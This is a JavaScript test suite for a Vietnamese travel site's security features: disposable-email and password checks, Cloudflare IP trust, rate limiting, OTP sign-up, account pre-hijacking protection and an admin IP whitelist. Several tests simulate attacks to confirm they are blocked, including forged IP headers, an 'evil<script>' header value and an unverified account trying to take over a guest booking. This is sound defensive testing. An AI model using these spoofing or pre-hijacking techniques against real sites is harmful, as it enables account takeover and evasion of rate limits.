import test from 'node:test';
import assert from 'node:assert/strict';
import http from 'node:http';
import { createRequire } from 'node:module';

const require = createRequire(import.meta.url);
// Deterministic tests: the HIBP breach screen has its own mocked test in security-demo.test.mjs
process.env.PASSWORD_BREACH_CHECK = 'false';
const app = require('../src/app');
const { getDb, closeDb } = require('../src/config/db');
const { ObjectId } = require('mongodb');
const bcrypt = require('bcryptjs');
const {
  canonicalizeEmail,
  isDisposableDomain,
  isAllowlistedDomain,
  validateSignupEmail,
  setMxResolver,
  DISPOSABLE_DOMAIN_COUNT
} = require('../src/services/emailValidator');
const { validateCustomerPasswordStrength } = require('../src/services/passwordPolicy');
const { hashOtp } = require('../src/services/emailService');
const {
  getClientIp,
  getRateLimitKey,
  isCloudflareIp,
  pruneMap,
  hashIpKey,
  parseWhitelistEntry,
  isIpAllowedByWhitelist,
  invalidateAdminIpWhitelistCache
} = require('../src/middlewares/security');

let server;
let baseUrl;
// Every integration request is attributed (via the loopback-trusted CF-Connecting-IP) to its own
// TEST-NET address so this file never shares rate-limit buckets with tests/app.test.mjs
const usedTestIps = new Set();
let testIpCounter = Math.floor(Math.random() * 200);
function freshTestIp() {
  testIpCounter = (testIpCounter % 250) + 1;
  const ip = `198.51.100.${testIpCounter}`;
  usedTestIps.add(ip);
  return ip;
}

function fakeReq({ peer, ip, cf }) {
  return {
    socket: { remoteAddress: peer },
    ip: ip || peer,
    get: (h) => (h.toLowerCase() === 'cf-connecting-ip' ? cf : undefined)
  };
}

function mergeCookies(current = '', setCookies = []) {
  const jar = new Map();
  for (const part of String(current || '').split(';').map((s) => s.trim()).filter(Boolean)) {
    const idx = part.indexOf('=');
    if (idx > 0) jar.set(part.slice(0, idx), part.slice(idx + 1));
  }
  for (const sc of setCookies) {
    const pair = String(sc || '').split(';')[0].trim();
    const idx = pair.indexOf('=');
    if (idx > 0) jar.set(pair.slice(0, idx), pair.slice(idx + 1));
  }
  return Array.from(jar.entries()).map(([k, v]) => `${k}=${v}`).join('; ');
}

function createCsrfClient(ip, initialCsrf, initialCookie) {
  let csrf = initialCsrf;
  let cookie = initialCookie;
  return {
    get csrf() { return csrf; },
    get cookie() { return cookie; },
    async postForm(path, fields = {}) {
      const res = await fetch(`${baseUrl}${path}`, {
        method: 'POST',
        redirect: 'manual',
        headers: { 'content-type': 'application/x-www-form-urlencoded', cookie, 'cf-connecting-ip': ip },
        body: new URLSearchParams({ _csrf: csrf, ...fields }).toString()
      });
      cookie = mergeCookies(cookie, res.headers.getSetCookie());
      csrf = res.headers.get('x-csrf-token') || csrf;
      return res;
    }
  };
}

async function getForm(path, ip) {
  const res = await fetch(`${baseUrl}${path}`, { headers: { 'cf-connecting-ip': ip } });
  const html = await res.text();
  const csrf = html.match(/name="_csrf"\s+value="([^"]+)"/)?.[1];
  const cookie = mergeCookies('', res.headers.getSetCookie());
  return { csrf, cookie };
}

// Mint a real session cookie through the app's own signer (same JWT claims, audience & cookie name)
function customerCookie(customerId, email) {
  const { signCustomerSession } = require('../src/middlewares/auth');
  let header = '';
  signCustomerSession({ cookie: (name, value) => { header = `${name}=${value}`; } }, { _id: customerId, email, fullName: 'QA', tokenVersion: 0 });
  return header;
}

test.before(async () => {
  await new Promise((resolve) => {
    server = http.createServer(app);
    server.listen(0, '127.0.0.1', () => {
      baseUrl = `http://127.0.0.1:${server.address().port}`;
      resolve();
    });
  });
});

test.after(async () => {
  try {
    const db = await getDb();
    const hashes = Array.from(usedTestIps).map((ip) => hashIpKey(ip));
    if (hashes.length) {
      await db.collection('RateLimitBuckets').deleteMany({ _id: { $regex: new RegExp(`:(?:${hashes.join('|')})$`) } });
    }
  } catch {}
  setMxResolver(null);
  if (server) await new Promise((resolve) => server.close(resolve));
  await closeDb();
});

// ---------------------------------------------------------------------------
// Unit: e-mail validation
// ---------------------------------------------------------------------------
test('Email canonicalization collapses Gmail dots, +tags and googlemail alias', () => {
  assert.equal(canonicalizeEmail(' A.B.C+promo@GoogleMail.com '), 'abc@gmail.com');
  assert.equal(canonicalizeEmail('john+x@outlook.com'), 'john@outlook.com');
  assert.equal(canonicalizeEmail('j.o.h.n@outlook.com'), 'j.o.h.n@outlook.com', 'dots only matter for Gmail');
});

test('Disposable domains are detected including subdomains', () => {
  assert.equal(isDisposableDomain('mailinator.com'), true);
  assert.equal(isDisposableDomain('abc.mailinator.com'), true);
  assert.equal(isDisposableDomain('yopmail.com'), true);
  assert.equal(isDisposableDomain('gmail.com'), false);
  assert.equal(isDisposableDomain('com'), false);
});

test('validateSignupEmail: format, disposable, MX, null-MX and fail-open on DNS outage', async () => {
  setMxResolver(async (domain) => {
    if (domain === 'good-mail.vn') return [{ exchange: 'mx.good-mail.vn', priority: 10 }];
    if (domain === 'null-mx.vn') return [{ exchange: '.', priority: 0 }];
    if (domain === 'flaky-dns.vn') throw Object.assign(new Error('timeout'), { code: 'ETIMEOUT' });
    throw Object.assign(new Error('not found'), { code: 'ENOTFOUND' });
  });
  try {
    assert.equal((await validateSignupEmail('not-an-email')).reason, 'invalid_format');
    assert.equal((await validateSignupEmail('a..b@good-mail.vn')).reason, 'invalid_format');
    assert.equal((await validateSignupEmail('x@mailinator.com')).reason, 'disposable');
    assert.equal((await validateSignupEmail('x@no-such-domain-hv.vn')).reason, 'no_mx');
    assert.equal((await validateSignupEmail('x@null-mx.vn')).reason, 'no_mx');
    const flaky = await validateSignupEmail('x@flaky-dns.vn');
    assert.equal(flaky.ok, true, 'Transient DNS failures must not block real customers');
    const good = await validateSignupEmail(' User.Name@Good-Mail.vn ');
    assert.equal(good.ok, true);
    assert.equal(good.email, 'user.name@good-mail.vn');
  } finally {
    setMxResolver(null);
  }
});

test('Full disposable blocklist is loaded and never contains a mainstream provider', () => {
  assert.ok(DISPOSABLE_DOMAIN_COUNT > 5000, `Only ${DISPOSABLE_DOMAIN_COUNT} disposable domains loaded`);
  for (const d of ['gmail.com', 'outlook.com', 'hotmail.com', 'yahoo.com', 'yahoo.com.vn', 'icloud.com', 'proton.me', 'fpt.vn', 'vnn.vn']) {
    assert.equal(isDisposableDomain(d), false, `${d} must not be treated as disposable`);
  }
});

test('EMAIL_DOMAIN_POLICY=strict only admits major providers, institutional suffixes and EMAIL_ALLOWED_DOMAINS', async () => {
  const prevPolicy = process.env.EMAIL_DOMAIN_POLICY;
  const prevAllowed = process.env.EMAIL_ALLOWED_DOMAINS;
  setMxResolver(async () => [{ exchange: 'mx.example', priority: 10 }]);
  try {
    process.env.EMAIL_DOMAIN_POLICY = 'open';
    assert.equal((await validateSignupEmail('sale@congty-abc.vn')).ok, true, 'Open policy accepts company mail');

    process.env.EMAIL_DOMAIN_POLICY = 'strict';
    process.env.EMAIL_ALLOWED_DOMAINS = 'congty-abc.vn, .partner.com';
    assert.equal((await validateSignupEmail('a@gmail.com')).ok, true);
    assert.equal((await validateSignupEmail('sv@student.hust.edu.vn')).ok, true, '.edu.vn suffix');
    assert.equal((await validateSignupEmail('sale@congty-abc.vn')).ok, true, 'Exact custom domain');
    assert.equal((await validateSignupEmail('x@team.partner.com')).ok, true, 'Custom suffix');
    assert.equal((await validateSignupEmail('x@random-shop.vn')).reason, 'not_allowed');
    assert.equal((await validateSignupEmail('x@notgmail.com')).reason, 'not_allowed', 'No loose substring matching');
    assert.equal((await validateSignupEmail('x@mailinator.com')).reason, 'disposable', 'Blocklist still wins');
    assert.equal(isAllowlistedDomain('evilgmail.com'), false);
  } finally {
    setMxResolver(null);
    if (prevPolicy === undefined) delete process.env.EMAIL_DOMAIN_POLICY; else process.env.EMAIL_DOMAIN_POLICY = prevPolicy;
    if (prevAllowed === undefined) delete process.env.EMAIL_ALLOWED_DOMAINS; else process.env.EMAIL_ALLOWED_DOMAINS = prevAllowed;
  }
});

// ---------------------------------------------------------------------------
// Unit: customer password policy
// ---------------------------------------------------------------------------
test('Customer password policy enforces every criterion', () => {
  const ctx = { email: 'nguyenvana@gmail.com', fullName: 'Nguyễn Văn Quang' };
  const reasons = (pw) => validateCustomerPasswordStrength(pw, ctx).errors.join(' | ');

  assert.equal(validateCustomerPasswordStrength('Hv#Tour2026', ctx).valid, true);
  assert.equal(validateCustomerPasswordStrength('Đà-Lạt#Mộng9', ctx).valid, true, 'Vietnamese characters are allowed');

  assert.match(reasons('Ab#1'), /tối thiểu 8/);
  assert.match(reasons(`Aa#1${'x'.repeat(70)}`), /tối đa 64/);
  assert.match(reasons('Aa#1' + 'ộ'.repeat(30)), /tối đa 64/, '>72 UTF-8 bytes would be silently truncated by bcrypt');
  assert.match(reasons('hv#tour2026'), /viết hoa/);
  assert.match(reasons('HV#TOUR2026'), /viết thường/);
  assert.match(reasons('Hv#TourAbc'), /chữ số/);
  assert.match(reasons('HvTour2026'), /ký tự đặc biệt/);
  assert.match(reasons('Hv#Tooooo26'), /lặp lại/);
  assert.match(reasons('P@ssw0rd!2026'), /phổ biến/, 'Leet-speak "password" is caught');
  assert.match(reasons('Matkhau#2026'), /phổ biến/);
  assert.match(reasons('Abc#123456'), /phổ biến/);
  assert.match(reasons('Nguyenvana#26'), /email/);
  assert.match(reasons('Quang#Hv2026'), /họ tên/);
  assert.match(reasons('Qu@ng#Hv2026'), /họ tên/, 'Leet-speak name is caught');
});

// ---------------------------------------------------------------------------
// Unit: client IP resolution & rate-limit keys
// ---------------------------------------------------------------------------
test('CF-Connecting-IP is ignored unless the request really came through Cloudflare', () => {
  const prev = process.env.TRUST_CLOUDFLARE;
  try {
    process.env.TRUST_CLOUDFLARE = 'true';
    // Attacker hits the origin directly with a forged header -> their real IP is used
    assert.equal(getClientIp(fakeReq({ peer: '203.0.113.9', cf: '1.2.3.4' })), '203.0.113.9');
    // Genuine Cloudflare edge peer -> header honoured
    assert.equal(getClientIp(fakeReq({ peer: '172.70.1.1', cf: '1.2.3.4' })), '1.2.3.4');
    // Behind a proxy hop (Vercel) whose resolved req.ip is a Cloudflare edge IP -> honoured
    assert.equal(getClientIp(fakeReq({ peer: '10.0.0.5', ip: '2606:4700:10::1', cf: '1.2.3.4' })), '1.2.3.4');
    // Garbage header never becomes a rate-limit key
    assert.equal(getClientIp(fakeReq({ peer: '172.70.1.1', cf: 'evil<script>' })), '172.70.1.1');

    process.env.TRUST_CLOUDFLARE = 'false';
    assert.equal(getClientIp(fakeReq({ peer: '172.70.1.1', cf: '1.2.3.4' })), '172.70.1.1');
    // Cloudflare Tunnel: cloudflared on the same host connects over loopback -> honoured
    assert.equal(getClientIp(fakeReq({ peer: '::ffff:127.0.0.1', cf: '1.2.3.4' })), '1.2.3.4');
  } finally {
    if (prev === undefined) delete process.env.TRUST_CLOUDFLARE; else process.env.TRUST_CLOUDFLARE = prev;
  }
  assert.equal(isCloudflareIp('104.16.0.1'), true);
  assert.equal(isCloudflareIp('8.8.8.8'), false);
});

test('IPv6 clients are rate-limited per /64, IPv4 per address', () => {
  const a = getRateLimitKey(fakeReq({ peer: '2001:db8:1:2:aaaa::1' }));
  const b = getRateLimitKey(fakeReq({ peer: '2001:0db8:0001:0002:ffff:ffff:ffff:ffff' }));
  const c = getRateLimitKey(fakeReq({ peer: '2001:db8:1:3::1' }));
  assert.equal(a, '2001:0db8:0001:0002::/64');
  assert.equal(a, b, 'Same /64 must share one bucket');
  assert.notEqual(a, c);
  assert.equal(getRateLimitKey(fakeReq({ peer: '::ffff:203.0.113.7' })), '203.0.113.7');
});

test('pruneMap evicts expired then oldest entries instead of wiping every counter', () => {
  const m = new Map();
  for (let i = 0; i < 12; i++) m.set(`k${i}`, { expired: i < 3 });
  pruneMap(m, 10, (v) => v.expired);
  assert.ok(m.size <= 10 && m.size >= 8, `size ${m.size}`);
  assert.ok(!m.has('k0') && m.has('k11'), 'Newest entries must survive');
});

// ---------------------------------------------------------------------------
// Integration: sign-up flow
// ---------------------------------------------------------------------------
test('POST /auth/register rejects disposable mailboxes before creating anything', async () => {
  const ip = freshTestIp();
  const { csrf, cookie } = await getForm('/auth/register', ip);
  const email = `qa-${Date.now()}@mailinator.com`;
  const res = await fetch(`${baseUrl}/auth/register`, {
    method: 'POST',
    redirect: 'manual',
    headers: { 'content-type': 'application/x-www-form-urlencoded', cookie, 'cf-connecting-ip': ip },
    body: new URLSearchParams({ _csrf: csrf, fullName: 'QA Disposable', email, password: 'Strong#Pass2026', confirmPassword: 'Strong#Pass2026' }).toString()
  });
  assert.equal(res.status, 200);
  const html = await res.text();
  assert.ok(html.includes('email tạm thời'), 'Expected disposable-email error');
  const db = await getDb();
  assert.equal(await db.collection('otp_verifications').countDocuments({ email }), 0);
  assert.equal(await db.collection('Customers').countDocuments({ email }), 0);
});

test('POST /auth/register enforces password criteria + confirmation and keeps the typed name/email', async () => {
  const ip = freshTestIp();
  const init = await getForm('/auth/register', ip);
  const client = createCsrfClient(ip, init.csrf, init.cookie);
  const email = `qa-pw-${Date.now()}@mailinator.com`;
  const post = (password, confirmPassword) => client.postForm('/auth/register', { fullName: 'QA Password', email, password, confirmPassword });

  const weak = await post('password123', 'password123');
  assert.equal(weak.status, 200);
  const weakHtml = await weak.text();
  assert.ok(weakHtml.includes('viết hoa') && weakHtml.includes('ký tự đặc biệt'), 'Every failed criterion is reported');
  assert.ok(weakHtml.includes(`value="${email}"`), 'Email is re-filled after a rejected password');
  assert.ok(weakHtml.includes('pwrules-password'), 'Live password checklist is rendered');

  const mismatch = await post('Hv#Tour2026', 'Hv#Tour2027');
  assert.ok((await mismatch.text()).includes('xác nhận không khớp'));
});

test('Portal password change rejects weak and reused passwords', async () => {
  const db = await getDb();
  const email = `qa-pwchange-${Date.now()}@hvtravel-qa.vn`;
  const customerId = new ObjectId();
  const currentHash = bcrypt.hashSync('Hv#Current2026', 4);
  await db.collection('Customers').insertOne({ _id: customerId, email, fullName: 'QA Change', passwordHash: currentHash, status: 'Active', createdAt: new Date() });
  try {
    const ip = freshTestIp();
    const { csrf, cookie: csrfCookie } = await getForm('/auth/login', ip);
    const client = createCsrfClient(ip, csrf, mergeCookies(csrfCookie, [customerCookie(customerId, email)]));
    const change = (newPassword, confirmPassword = newPassword) => client.postForm('/portal/password', {
      currentPassword: 'Hv#Current2026',
      newPassword,
      confirmPassword
    });

    assert.match((await change('abc12345')).headers.get('location'), /^\/portal\?tab=profile&msg=password_invalid(#mat-khau)?$/);
    assert.equal((await change('Hv#Next2026', 'Hv#Other2026')).headers.get('location'), '/portal?tab=profile&msg=password_mismatch');
    assert.equal((await change('Hv#Current2026')).headers.get('location'), '/portal?tab=profile&msg=password_same');
    assert.equal((await db.collection('Customers').findOne({ _id: customerId })).passwordHash, currentHash, 'Password unchanged');
  } finally {
    await db.collection('Customers').deleteOne({ _id: customerId });
  }
});

test('Sign-up OTP: wrong code counts attempts, right code creates a verified account exactly once', async () => {
  const db = await getDb();
  const email = `qa-signup-${Date.now()}@hvtravel-qa.vn`;
  const otp = '482913';
  const passwordHash = bcrypt.hashSync('StrongPass123', 4);
  const recordId = new ObjectId();
  await db.collection('otp_verifications').insertOne({
    _id: recordId,
    email,
    canonical: email,
    type: 'signup',
    otp: hashOtp(email, otp),
    expiresAt: new Date(Date.now() + 10 * 60 * 1000),
    purgeAt: new Date(Date.now() + 60 * 60 * 1000),
    isUsed: false,
    attempts: 0,
    payload: { fullName: 'QA Signup', phoneNumber: '', passwordHash },
    createdAt: new Date()
  });

  try {
    const ip = freshTestIp();
    const { csrf, cookie } = await getForm(`/auth/verify-email?email=${encodeURIComponent(email)}`, ip);
    const client = createCsrfClient(ip, csrf, cookie);
    const submit = (code) => client.postForm('/auth/verify-email', { email, otp: code });

    const wrong = await submit('000000');
    assert.equal(wrong.status, 200);
    assert.ok((await wrong.text()).includes('không chính xác'));
    assert.equal((await db.collection('otp_verifications').findOne({ _id: recordId })).attempts, 1);
    assert.equal(await db.collection('Customers').countDocuments({ email }), 0, 'No account before verification');

    const ok = await submit(otp);
    assert.equal(ok.status, 302);
    assert.equal(ok.headers.get('location'), '/portal?msg=welcome_verified');
    assert.ok(ok.headers.getSetCookie().some((c) => c.startsWith('hv_node_customer=')), 'Session issued after verification');

    const created = await db.collection('Customers').findOne({ email });
    assert.ok(created, 'Account created after OTP');
    assert.ok(created.emailVerifiedAt instanceof Date);
    assert.equal(created.passwordHash, passwordHash);
    const consumed = await db.collection('otp_verifications').findOne({ _id: recordId });
    assert.equal(consumed.isUsed, true);
    assert.equal(consumed.payload, undefined, 'Pending password hash must be wiped after use');

    const replay = await submit(otp);
    assert.equal(replay.status, 200, 'Re-using a consumed code must fail');
    assert.equal(await db.collection('Customers').countDocuments({ email }), 1);
  } finally {
    await db.collection('Customers').deleteMany({ email });
    await db.collection('otp_verifications').deleteMany({ email });
  }
});

test('Account pre-hijacking: unverified accounts cannot see or cancel guest bookings made with their e-mail', async () => {
  const db = await getDb();
  const email = `qa-victim-${Date.now()}@hvtravel-qa.vn`;
  const customerId = new ObjectId();
  const bookingId = new ObjectId();
  const bookingCode = `HVQA${Date.now().toString().slice(-8)}`;

  // Legacy NodeJS-Web sign-up: stamped emailVerified:true without any proof of mailbox ownership
  await db.collection('Customers').insertOne({
    _id: customerId,
    email,
    fullName: 'QA Attacker',
    passwordHash: bcrypt.hashSync('StrongPass123', 4),
    status: 'Active',
    emailVerified: true,
    tags: ['NodeJS-Web'],
    createdAt: new Date()
  });
  // Guest booking by the real mailbox owner (no customerId)
  await db.collection('Bookings').insertOne({
    _id: bookingId,
    bookingCode,
    contactInfo: { email, phone: '0900000000', fullName: 'QA Victim' },
    status: 'Pending',
    paymentStatus: 'Unpaid',
    totalAmount: 1000000,
    participantsCount: 1,
    tourSnapshot: { name: 'QA Tour', startDate: new Date(Date.now() + 7 * 86400000) },
    createdAt: new Date()
  });

  try {
    const ip = freshTestIp();
    const cookieSession = customerCookie(customerId, email);
    const { csrf, cookie: csrfCookie } = await getForm('/auth/login', ip);
    const cookie = `${csrfCookie}; ${cookieSession}`;

    const portal = await fetch(`${baseUrl}/portal`, { headers: { cookie, 'cf-connecting-ip': ip } });
    assert.equal(portal.status, 200);
    const html = await portal.text();
    assert.ok(!html.includes(bookingCode), 'Unverified account must NOT see guest booking linked only by e-mail');
    assert.ok(html.includes('/portal/verify-email'), 'Portal must offer e-mail verification');

    const cancel = await fetch(`${baseUrl}/portal/cancel/${bookingId}`, {
      method: 'POST',
      redirect: 'manual',
      headers: { 'content-type': 'application/x-www-form-urlencoded', cookie, 'cf-connecting-ip': ip },
      body: new URLSearchParams({ _csrf: csrf, reason: 'hijack' }).toString()
    });
    assert.equal(cancel.status, 403);
    assert.equal((await db.collection('Bookings').findOne({ _id: bookingId })).cancellationRequest, undefined);

    // After proving mailbox ownership the same booking becomes visible
    await db.collection('Customers').updateOne({ _id: customerId }, { $set: { emailVerifiedAt: new Date() } });
    const { invalidateAuthTokenCache } = require('../src/middlewares/auth');
    invalidateAuthTokenCache('Customers', String(customerId));
    const portalAfter = await fetch(`${baseUrl}/portal`, { headers: { cookie, 'cf-connecting-ip': ip } });
    assert.ok((await portalAfter.text()).includes(bookingCode), 'Verified owner must see the guest booking');
  } finally {
    await db.collection('Customers').deleteOne({ _id: customerId });
    await db.collection('Bookings').deleteOne({ _id: bookingId });
  }
});

// ---------------------------------------------------------------------------
// Integration: search / API rate limiting
// ---------------------------------------------------------------------------
test('Search & tour API are rate-limited per client (shared quota, 429 after the limit)', async () => {
  const ip = freshTestIp();
  const limit = parseInt(process.env.SEARCH_RATE_LIMIT_PER_MIN, 10) || 40;
  // The JSON API needs the per-client token embedded in every page (bound to this client's IP)
  const homeHtml = await (await fetch(`${baseUrl}/`, { headers: { 'cf-connecting-ip': ip } })).text();
  const apiToken = homeHtml.match(/name="hv-api-token"\s+content="([^"]+)"/)?.[1];
  assert.ok(apiToken, 'Pages must embed the hv-api-token meta tag');
  let lastStatus = 0;
  let firstLimitedAt = -1;
  for (let i = 0; i < limit + 2; i++) {
    // Alternate between the HTML search page and the JSON API: they share one search bucket
    const url = i % 2 === 0 ? `/tours?search=qa${i}` : '/api/tours?limit=1';
    const res = await fetch(`${baseUrl}${url}`, { headers: { 'cf-connecting-ip': ip, 'x-hv-client': apiToken } });
    await res.arrayBuffer();
    lastStatus = res.status;
    if (res.status === 429 && firstLimitedAt < 0) firstLimitedAt = i;
  }
  assert.equal(lastStatus, 429);
  assert.equal(firstLimitedAt, limit, `Expected the ${limit + 1}th request to be throttled`);

  // Plain first-page browsing (no search params) is not counted against the search quota
  const browse = await fetch(`${baseUrl}/tours`, { headers: { 'cf-connecting-ip': ip } });
  assert.equal(browse.status, 200);

  // A different client is unaffected
  const other = await fetch(`${baseUrl}/tours?search=sapa`, { headers: { 'cf-connecting-ip': freshTestIp() } });
  assert.equal(other.status, 200);
});

test('Global anti-DDoS rate limiter throttles a client at 60 req/min with 429', async () => {
  const ip = freshTestIp();
  const limit = parseInt(process.env.GLOBAL_DDOS_LIMIT_PER_MIN, 10) || 60;
  assert.equal(limit, 60, 'Default globalDdosLimiter should be 60 req/min');
  let firstLimitedAt = -1;
  let lastStatus = 0;
  for (let i = 0; i < limit + 2; i++) {
    const res = await fetch(`${baseUrl}/robots.txt`, { headers: { 'cf-connecting-ip': ip } });
    await res.arrayBuffer();
    lastStatus = res.status;
    if (res.status === 429 && firstLimitedAt < 0) firstLimitedAt = i;
  }
  assert.equal(lastStatus, 429);
  assert.equal(firstLimitedAt, limit, `Expected request #${limit + 1} to be blocked with 429`);

  // Another client IP remains unaffected
  const other = await fetch(`${baseUrl}/robots.txt`, { headers: { 'cf-connecting-ip': freshTestIp() } });
  assert.equal(other.status, 200);
});

// ---------------------------------------------------------------------------
// Unit & Integration: Admin IP Whitelist (IPv4/IPv6/CIDR, anti-lockout, escape hatch)
// ---------------------------------------------------------------------------
test('Admin IP Whitelist parser and matcher handle IPv4, IPv6, CIDR and reject invalid inputs', () => {
  assert.equal(parseWhitelistEntry('203.0.113.10')?.cidr, '203.0.113.10');
  assert.equal(parseWhitelistEntry('::ffff:203.0.113.10')?.cidr, '203.0.113.10');
  assert.equal(parseWhitelistEntry('113.161.10.0/24')?.cidr, '113.161.10.0/24');
  assert.equal(parseWhitelistEntry('2001:db8::/32')?.cidr, '2001:db8::/32');
  assert.equal(parseWhitelistEntry('999.1.1.1'), null);
  assert.equal(parseWhitelistEntry('113.161.10.0/33'), null);
  assert.equal(parseWhitelistEntry('not-an-ip'), null);

  const cfg = { allowLoopback: true, effectiveEntries: [{ cidr: '113.161.10.0/24' }, { cidr: '2001:db8::/64' }] };
  assert.equal(isIpAllowedByWhitelist('113.161.10.42', cfg), true);
  assert.equal(isIpAllowedByWhitelist('113.161.11.42', cfg), false);
  assert.equal(isIpAllowedByWhitelist('2001:db8::abcd', cfg), true);
  assert.equal(isIpAllowedByWhitelist('2001:db9::1', cfg), false);
  assert.equal(isIpAllowedByWhitelist('127.0.0.1', cfg), true);
  assert.equal(isIpAllowedByWhitelist('127.0.0.1', { ...cfg, allowLoopback: false }), false);
});

test('Admin IP Whitelist protects /admin & /api/dashboard/*, enforces anti-lockout, and respects .env escape hatch', async () => {
  const db = await getDb();
  const { signAdminSession } = require('../src/middlewares/auth');
  const prevDoc = await db.collection('siteSettings').findOne({ settingsKey: 'hv_admin_ip_whitelist' });
  const prevEnvList = process.env.ADMIN_IP_WHITELIST;
  const prevEnvDisable = process.env.ADMIN_IP_WHITELIST_DISABLE;

  const adminId = new ObjectId();
  const adminEmail = `qa-wl-${Date.now()}@hvtravel.vn`;
  await db.collection('Users').insertOne({
    _id: adminId,
    email: adminEmail,
    fullName: 'QA Whitelist Admin',
    role: 'Admin',
    status: 'Active',
    tokenVersion: 0,
    twoFactorEnabled: true,
    passwordChangedAt: new Date(),
    createdAt: new Date()
  });

  const adminIp = freshTestIp();
  const outsiderIp = freshTestIp();
  const envAllowedIp = freshTestIp();

  let adminCookie = '';
  signAdminSession({ cookie: (name, value) => { adminCookie = `${name}=${value}`; } }, { _id: adminId, email: adminEmail, fullName: 'QA', role: 'Admin', tokenVersion: 0 });

  async function getAdminCsrf(ip) {
    const res = await fetch(`${baseUrl}/admin/security`, { headers: { 'cf-connecting-ip': ip, cookie: adminCookie } });
    assert.equal(res.status, 200);
    const html = await res.text();
    const csrf = html.match(/name="_csrf"\s+value="([^"]+)"/)?.[1];
    const setCookies = res.headers.getSetCookie().map((c) => c.split(';')[0]);
    return { csrf, cookie: [adminCookie, ...setCookies].filter(Boolean).join('; ') };
  }

  try {
    delete process.env.ADMIN_IP_WHITELIST;
    delete process.env.ADMIN_IP_WHITELIST_DISABLE;
    await db.collection('siteSettings').deleteOne({ settingsKey: 'hv_admin_ip_whitelist' });
    invalidateAdminIpWhitelistCache();

    // 1. Disabled by default: outsider can load /admin/login
    const openLogin = await fetch(`${baseUrl}/admin/login`, { headers: { 'cf-connecting-ip': outsiderIp } });
    assert.equal(openLogin.status, 200);

    // 1b. Every single-purpose tab renders cleanly (1 tab = 1 feature)
    const secTabChecks = [
      ['whitelist', 'Danh sách trắng IP Quản trị'],
      ['waf', 'Danh sách chặn IP (Blocklist)'],
      ['users', 'Phân quyền Tối thiểu (RBAC)'],
      ['policy', 'Chính sách Bắt buộc toàn tổ chức'],
      ['backup', 'Sao lưu Tự động, Xác minh SHA-256'],
      ['logs', 'Nhật ký Kiểm toán &amp; Xuất dữ liệu SIEM']
    ];
    for (const [tabName, expectedHeading] of secTabChecks) {
      const r = await fetch(`${baseUrl}/admin/security?tab=${tabName}`, { headers: { 'cf-connecting-ip': adminIp, cookie: adminCookie } });
      assert.equal(r.status, 200, `Expected 200 on /admin/security?tab=${tabName}`);
      const h = await r.text();
      assert.ok(h.includes(expectedHeading), `Tab ${tabName} should display "${expectedHeading}"`);
    }
    const accTabChecks = [
      ['password', 'Đổi mật khẩu tài khoản quản trị'],
      ['2fa', 'Xác thực 2 lớp (2FA'],
      ['passkey', 'Passkey / Windows Hello Quản trị'],
      ['sessions', 'Phiên đăng nhập quản trị đang hoạt động']
    ];
    for (const [tabName, expectedHeading] of accTabChecks) {
      const r = await fetch(`${baseUrl}/admin/account/security?tab=${tabName}`, { headers: { 'cf-connecting-ip': adminIp, cookie: adminCookie } });
      assert.equal(r.status, 200, `Expected 200 on /admin/account/security?tab=${tabName}`);
      const h = await r.text();
      assert.ok(h.includes(expectedHeading), `Account tab ${tabName} should display "${expectedHeading}"`);
    }

    // 2. Anti-lockout: trying to enable without whitelisting current adminIp must fail
    const s1 = await getAdminCsrf(adminIp);
    const adminClient = createCsrfClient(adminIp, s1.csrf, s1.cookie);
    const lockoutAttempt = await adminClient.postForm('/admin/security/ip-whitelist/toggle', { enabled: 'on', allowLoopback: 'on' });
    assert.equal(lockoutAttempt.status, 302);
    assert.match(lockoutAttempt.headers.get('location') || '', /err=whitelist_lockout/);

    // 3. Add current IP + enable whitelist
    const addRes = await adminClient.postForm('/admin/security/ip-whitelist/add', { useCurrentIp: '1' });
    assert.equal(addRes.status, 302);
    assert.match(addRes.headers.get('location') || '', /msg=whitelist_added/);

    const enableRes = await adminClient.postForm('/admin/security/ip-whitelist/toggle', { enabled: 'on', allowLoopback: 'on' });
    assert.equal(enableRes.status, 302);
    assert.match(enableRes.headers.get('location') || '', /msg=whitelist_saved/);

    // 4. Allowed adminIp still passes; outsiderIp is blocked on /admin/login and /api/dashboard/revenue
    const allowedSec = await fetch(`${baseUrl}/admin/security`, { headers: { 'cf-connecting-ip': adminIp, cookie: adminCookie } });
    assert.equal(allowedSec.status, 200);

    const blockedLogin = await fetch(`${baseUrl}/admin/login`, { headers: { 'cf-connecting-ip': outsiderIp } });
    assert.equal(blockedLogin.status, 403);

    const blockedApi = await fetch(`${baseUrl}/api/dashboard/revenue`, { headers: { 'cf-connecting-ip': outsiderIp, cookie: adminCookie } });
    assert.equal(blockedApi.status, 403);
    const blockedJson = await blockedApi.json();
    assert.equal(blockedJson.code, 'ADMIN_IP_NOT_WHITELISTED');

    const auditHit = await db.collection('AuditLogs').findOne({ action: 'ADMIN_IP_WHITELIST_BLOCKED', ipAddress: outsiderIp });
    assert.ok(auditHit, 'Blocked non-whitelisted admin request must be audited');

    // 5. Anti-lockout on remove: cannot remove the IP keeping the current admin allowed
    const rmRes = await adminClient.postForm('/admin/security/ip-whitelist/remove', { cidr: adminIp });
    assert.equal(rmRes.status, 302);
    assert.match(rmRes.headers.get('location') || '', /err=whitelist_lockout/);

    // 6. .env ADMIN_IP_WHITELIST adds an always-allowed IP
    process.env.ADMIN_IP_WHITELIST = `${envAllowedIp}/32`;
    const envAllowed = await fetch(`${baseUrl}/admin/login`, { headers: { 'cf-connecting-ip': envAllowedIp } });
    assert.equal(envAllowed.status, 200);

    // 7. Emergency escape hatch disables enforcement immediately
    process.env.ADMIN_IP_WHITELIST_DISABLE = 'true';
    const escaped = await fetch(`${baseUrl}/admin/login`, { headers: { 'cf-connecting-ip': outsiderIp } });
    assert.equal(escaped.status, 200);
  } finally {
    if (prevEnvList === undefined) delete process.env.ADMIN_IP_WHITELIST;
    else process.env.ADMIN_IP_WHITELIST = prevEnvList;
    if (prevEnvDisable === undefined) delete process.env.ADMIN_IP_WHITELIST_DISABLE;
    else process.env.ADMIN_IP_WHITELIST_DISABLE = prevEnvDisable;

    if (prevDoc) {
      await db.collection('siteSettings').replaceOne({ settingsKey: 'hv_admin_ip_whitelist' }, prevDoc, { upsert: true });
    } else {
      await db.collection('siteSettings').deleteOne({ settingsKey: 'hv_admin_ip_whitelist' });
    }
    invalidateAdminIpWhitelistCache();
    await db.collection('Users').deleteOne({ _id: adminId });
    await db.collection('AuditLogs').deleteMany({ actorEmail: adminEmail });
    await db.collection('AuditLogs').deleteMany({ action: 'ADMIN_IP_WHITELIST_BLOCKED', ipAddress: outsiderIp });
  }
});

